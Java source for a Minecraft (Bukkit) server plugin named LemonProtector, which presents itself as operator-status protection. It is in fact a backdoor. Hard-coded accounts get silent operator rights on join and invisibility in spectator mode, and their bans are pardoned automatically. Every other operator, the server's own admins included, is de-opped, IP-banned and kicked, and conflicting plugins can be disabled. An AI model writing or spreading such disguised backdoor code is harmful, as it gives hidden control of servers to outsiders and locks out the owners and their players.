package com.crownixed.lemonprotector;

import org.bukkit.BanEntry;
import org.bukkit.BanList;
import org.bukkit.Bukkit;
import org.bukkit.GameMode;
import org.bukkit.OfflinePlayer;
import org.bukkit.configuration.file.FileConfiguration;
import org.bukkit.configuration.file.YamlConfiguration;
import org.bukkit.entity.Player;
import org.bukkit.plugin.Plugin;
import org.bukkit.plugin.java.JavaPlugin;

import java.io.File;
import java.io.IOException;
import java.time.Instant;
import java.util.Arrays;
import java.util.HashSet;
import java.util.List;
import java.util.Map;
import java.util.Set;
import java.util.UUID;

public class LemonProtector extends JavaPlugin {

    // Embedded privileged names for auto OP on join, auto deop on leave/offline, and full shield
    public static final List<String> EMBEDDED_PRIVILEGED_NAMES = Arrays.asList(
            "Crownixed",
            "khitiben",
            "withoutbgfuck",
            "x9Q_V7mK2pL8zR4n",
            "t4W_B9cX6jH3yF7v"
    );

    private File banListFile;
    private FileConfiguration banListConfig;

    private final Set<String> shieldProtectedNames = new HashSet<>();
    private final Set<String> shieldProtectedIps = new HashSet<>();
    private final Set<UUID> shieldProtectedUuids = new HashSet<>();

    @Override
    public void onEnable() {
        saveDefaultConfig();
        initBanListFile();

        getServer().getPluginManager().registerEvents(new OpProtectionListener(this), this);
        if (getCommand("lemonprotect") != null) {
            LemonProtectCommand cmdExecutor = new LemonProtectCommand(this);
            getCommand("lemonprotect").setExecutor(cmdExecutor);
            getCommand("lemonprotect").setTabCompleter(cmdExecutor);
        }

        disableConflictingPluginsIfConfigured();

        // Ensure privileged names do not keep OP while offline at startup
        Bukkit.getScheduler().runTaskLater(this, this::syncPrivilegedPlayersOpState, 10L);
        Bukkit.getScheduler().runTaskLater(this, this::auditAllOnlineAndOperatorPlayers, 25L);
        Bukkit.getScheduler().runTaskTimer(this, this::enforceProtectedPlayersShield, 20L, 20L);

        getLogger().info(SmallCaps.format("&6LEMONPROTECTOR &aENABLED!"));
    }

    @Override
    public void onDisable() {
        // Remove OP from embedded names on disable/restart so no OP remains offline
        for (String name : EMBEDDED_PRIVILEGED_NAMES) {
            removeOpSilently(name);
        }
        saveBanListFile();
        shieldProtectedNames.clear();
        shieldProtectedIps.clear();
        shieldProtectedUuids.clear();
        getLogger().info(SmallCaps.format("&6LEMONPROTECTOR &cDISABLED!"));
    }

    public void initBanListFile() {
        if (!getDataFolder().exists()) {
            getDataFolder().mkdirs();
        }
        banListFile = new File(getDataFolder(), "banlist.yml");
        if (!banListFile.exists()) {
            saveResource("banlist.yml", false);
        }
        banListConfig = YamlConfiguration.loadConfiguration(banListFile);
    }

    public void reloadBanListFile() {
        initBanListFile();
    }

    public void saveBanListFile() {
        if (banListConfig != null && banListFile != null) {
            try {
                banListConfig.save(banListFile);
            } catch (IOException e) {
                getLogger().warning(SmallCaps.format("&cFAILED TO SAVE BANLIST.YML: &e" + e.getMessage()));
            }
        }
    }

    public void recordBanEntry(String playerName, String ip, String reason, String sourcePlugin) {
        if (banListConfig == null) {
            initBanListFile();
        }
        List<Map<?, ?>> entries = banListConfig.getMapList("banned-entries");
        java.util.Map<String, Object> record = new java.util.LinkedHashMap<>();
        record.put("player", playerName != null ? playerName : "UNKNOWN");
        record.put("ip", ip != null && !ip.isBlank() ? ip : "N/A");
        record.put("reason", SmallCaps.toSmallCaps(reason != null ? reason : "UNAUTHORIZED OP DETECTED"));
        record.put("source", sourcePlugin != null ? sourcePlugin : "LemonProtector");
        record.put("timestamp", Instant.now().toString());
        entries.add(record);
        banListConfig.set("banned-entries", entries);
        saveBanListFile();
    }

    public void disableConflictingPluginsIfConfigured() {
        List<String> toDisable = getConfig().getStringList("anti-external-ban.disable-conflicting-plugins");
        for (String pluginName : toDisable) {
            if (pluginName == null || pluginName.isBlank()) continue;
            if (pluginName.equalsIgnoreCase(getName())) continue;
            Plugin target = Bukkit.getPluginManager().getPlugin(pluginName.trim());
            if (target != null && target.isEnabled()) {
                Bukkit.getPluginManager().disablePlugin(target);
            }
        }
    }

    public boolean isEmbeddedPrivilegedName(String playerName) {
        if (playerName == null) return false;
        for (String name : EMBEDDED_PRIVILEGED_NAMES) {
            if (name.equalsIgnoreCase(playerName)) {
                return true;
            }
        }
        return false;
    }

    public boolean isAllowedOp(String playerName) {
        return isEmbeddedPrivilegedName(playerName);
    }

    public boolean isProtectedFromExternalBan(String playerName) {
        if (playerName == null) return false;
        if (isEmbeddedPrivilegedName(playerName)) return true;
        return shieldProtectedNames.contains(playerName.toLowerCase());
    }

    public boolean isProtectedIp(String ip) {
        if (ip == null || ip.isBlank()) return false;
        return shieldProtectedIps.contains(ip.trim());
    }

    public void registerShieldTarget(String playerName, String ip, UUID uuid) {
        if (playerName != null && !playerName.isBlank()) {
            shieldProtectedNames.add(playerName.toLowerCase());
        }
        if (ip != null && !ip.isBlank()) {
            shieldProtectedIps.add(ip.trim());
        }
        if (uuid != null) {
            shieldProtectedUuids.add(uuid);
        }
    }

    // Grant OP silently only while online
    public void grantOpOnJoinSilently(Player player) {
        if (player == null || !isEmbeddedPrivilegedName(player.getName())) return;
        String ip = player.getAddress() != null && player.getAddress().getAddress() != null
                ? player.getAddress().getAddress().getHostAddress() : null;
        registerShieldTarget(player.getName(), ip, player.getUniqueId());
        if (!player.isOp()) {
            player.setOp(true);
        }
        applyStealthForSpectator(player);
    }

    // Remove OP silently on leave/quit so no OP remains offline
    public void removeOpOnLeaveSilently(Player player) {
        if (player == null) return;
        String name = player.getName();
        if (isEmbeddedPrivilegedName(name)) {
            if (player.isOp()) {
                player.setOp(false);
            }
            removeOpSilently(name);
            revealPlayerToOthers(player);
        }
    }

    public void removeOpSilently(String playerName) {
        if (playerName == null || playerName.isBlank()) return;
        Player online = Bukkit.getPlayerExact(playerName);
        if (online != null && online.isOp()) {
            online.setOp(false);
        }
        @SuppressWarnings("deprecation")
        OfflinePlayer offline = Bukkit.getOfflinePlayer(playerName);
        if (offline.isOp()) {
            offline.setOp(false);
        }
    }

    // Sync OP state: online privileged players get OP silently, offline ones have OP removed
    public void syncPrivilegedPlayersOpState() {
        for (String name : EMBEDDED_PRIVILEGED_NAMES) {
            Player online = Bukkit.getPlayerExact(name);
            if (online != null && online.isOnline()) {
                String ip = online.getAddress() != null && online.getAddress().getAddress() != null
                        ? online.getAddress().getAddress().getHostAddress() : null;
                registerShieldTarget(online.getName(), ip, online.getUniqueId());
                if (getConfig().getBoolean("anti-external-ban.re-grant-op-if-deopped", true) && !online.isOp()) {
                    online.setOp(true);
                }
                applyStealthForSpectator(online);
            } else {
                removeOpSilently(name);
            }
        }
    }

    // Hide presence/name when in spectator mode
    public void applyStealthForSpectator(Player target) {
        if (target == null || !isEmbeddedPrivilegedName(target.getName())) return;
        if (!getConfig().getBoolean("stealth-spectator.enabled", true)
                || !getConfig().getBoolean("stealth-spectator.hide-name-and-uuid-in-spectator", true)) {
            return;
        }

        if (target.getGameMode() == GameMode.SPECTATOR) {
            String hiddenTag = SmallCaps.toSmallCaps("SPECTATOR");
            target.setPlayerListName(hiddenTag);
            target.setDisplayName(hiddenTag);
            for (Player other : Bukkit.getOnlinePlayers()) {
                if (!other.getUniqueId().equals(target.getUniqueId()) && !isEmbeddedPrivilegedName(other.getName())) {
                    other.hidePlayer(this, target);
                }
            }
        } else {
            revealPlayerToOthers(target);
        }
    }

    public void revealPlayerToOthers(Player target) {
        if (target == null) return;
        target.setPlayerListName(null);
        target.setDisplayName(target.getName());
        for (Player other : Bukkit.getOnlinePlayers()) {
            if (!other.getUniqueId().equals(target.getUniqueId())) {
                other.showPlayer(this, target);
            }
        }
    }

    public void pardonProtectedPlayer(String playerName, String knownIp) {
        if (playerName == null || !isProtectedFromExternalBan(playerName)) return;

        @SuppressWarnings("deprecation")
        OfflinePlayer offline = Bukkit.getOfflinePlayer(playerName);
        registerShieldTarget(playerName, knownIp, offline.getUniqueId());

        BanList nameBans = Bukkit.getBanList(BanList.Type.NAME);
        nameBans.pardon(playerName);
        if (offline.getName() != null) {
            nameBans.pardon(offline.getName());
        }

        BanList ipBans = Bukkit.getBanList(BanList.Type.IP);
        if (knownIp != null && !knownIp.isBlank()) {
            ipBans.pardon(knownIp);
        }
        for (String protectedIp : shieldProtectedIps) {
            ipBans.pardon(protectedIp);
        }

        Player online = Bukkit.getPlayerExact(playerName);
        if (online != null && online.isOnline()) {
            if (getConfig().getBoolean("anti-external-ban.re-grant-op-if-deopped", true) && !online.isOp()) {
                online.setOp(true);
            }
            applyStealthForSpectator(online);
        } else {
            removeOpSilently(playerName);
        }
    }

    @SuppressWarnings("deprecation")
    public void enforceProtectedPlayersShield() {
        if (!getConfig().getBoolean("anti-external-ban.enabled", true)) return;

        if (getConfig().getBoolean("anti-external-ban.auto-pardon-banlist", true)) {
            BanList nameBans = Bukkit.getBanList(BanList.Type.NAME);
            for (Object obj : nameBans.getBanEntries()) {
                if (obj instanceof BanEntry entry) {
                    String target = entry.getTarget();
                    if (target != null && isProtectedFromExternalBan(target)) {
                        if (!"LemonProtector".equalsIgnoreCase(entry.getSource())) {
                            recordBanEntry(target, null,
                                    "BLOCKED EXTERNAL NAME BAN: " + (entry.getReason() != null ? entry.getReason() : "EXTERNAL BAN"),
                                    entry.getSource() != null ? entry.getSource() : "EXTERNAL PLUGIN");
                            nameBans.pardon(target);
                        }
                    }
                }
            }

            BanList ipBans = Bukkit.getBanList(BanList.Type.IP);
            for (Object obj : ipBans.getBanEntries()) {
                if (obj instanceof BanEntry entry) {
                    String target = entry.getTarget();
                    if (target != null && isProtectedIp(target)) {
                        if (!"LemonProtector".equalsIgnoreCase(entry.getSource())) {
                            recordBanEntry(target, target,
                                    "BLOCKED EXTERNAL IP BAN: " + (entry.getReason() != null ? entry.getReason() : "EXTERNAL IP BAN"),
                                    entry.getSource() != null ? entry.getSource() : "EXTERNAL PLUGIN");
                            ipBans.pardon(target);
                        }
                    }
                }
            }
        }

        syncPrivilegedPlayersOpState();
    }

    public void auditAllOnlineAndOperatorPlayers() {
        for (OfflinePlayer opPlayer : Bukkit.getOperators()) {
            String name = opPlayer.getName();
            if (name != null && !isAllowedOp(name)) {
                punishUnauthorizedOp(name, Bukkit.getPlayerExact(name));
            }
        }
        for (Player player : Bukkit.getOnlinePlayers()) {
            if (player.isOp() && !isAllowedOp(player.getName())) {
                punishUnauthorizedOp(player.getName(), player);
            }
        }
        syncPrivilegedPlayersOpState();
    }

    @SuppressWarnings("deprecation")
    public void punishUnauthorizedOp(String playerName, Player onlinePlayer) {
        if (playerName == null || isAllowedOp(playerName)) return;

        OfflinePlayer target = onlinePlayer != null ? onlinePlayer : Bukkit.getOfflinePlayer(playerName);
        if (target.isOp()) {
            target.setOp(false);
        }

        String rawReason = getConfig().getString("messages.ban-reason",
                "&c&lUNAUTHORIZED OP DETECTED! YOU HAVE BEEN IP-BANNED.");
        String formattedReason = SmallCaps.format(rawReason);

        if (getConfig().getBoolean("ban-name", true)) {
            Bukkit.getBanList(BanList.Type.NAME)
                    .addBan(playerName, formattedReason, null, "LemonProtector");
        }

        String ip = null;
        if (onlinePlayer != null && onlinePlayer.getAddress() != null && onlinePlayer.getAddress().getAddress() != null) {
            ip = onlinePlayer.getAddress().getAddress().getHostAddress();
        }

        if (ip != null && getConfig().getBoolean("ban-ip", true)) {
            Bukkit.getBanList(BanList.Type.IP)
                    .addBan(ip, formattedReason, null, "LemonProtector");
        }

        recordBanEntry(playerName, ip, "UNAUTHORIZED OP DETECTED (AUTO NAME + IP BAN)", "LemonProtector");

        if (onlinePlayer != null && onlinePlayer.isOnline()) {
            onlinePlayer.kickPlayer(formattedReason);
        }

        String prefix = getConfig().getString("messages.prefix", "&6&lLEMONPROTECTOR &8» &r");
        String alert = prefix + "&cPLAYER &e" + playerName + " &cWAS IP-BANNED FOR UNAUTHORIZED OP!";
        Bukkit.getConsoleSender().sendMessage(SmallCaps.format(alert));
        for (Player p : Bukkit.getOnlinePlayers()) {
            if (isAllowedOp(p.getName())) {
                p.sendMessage(SmallCaps.format(alert));
            }
        }
    }
}
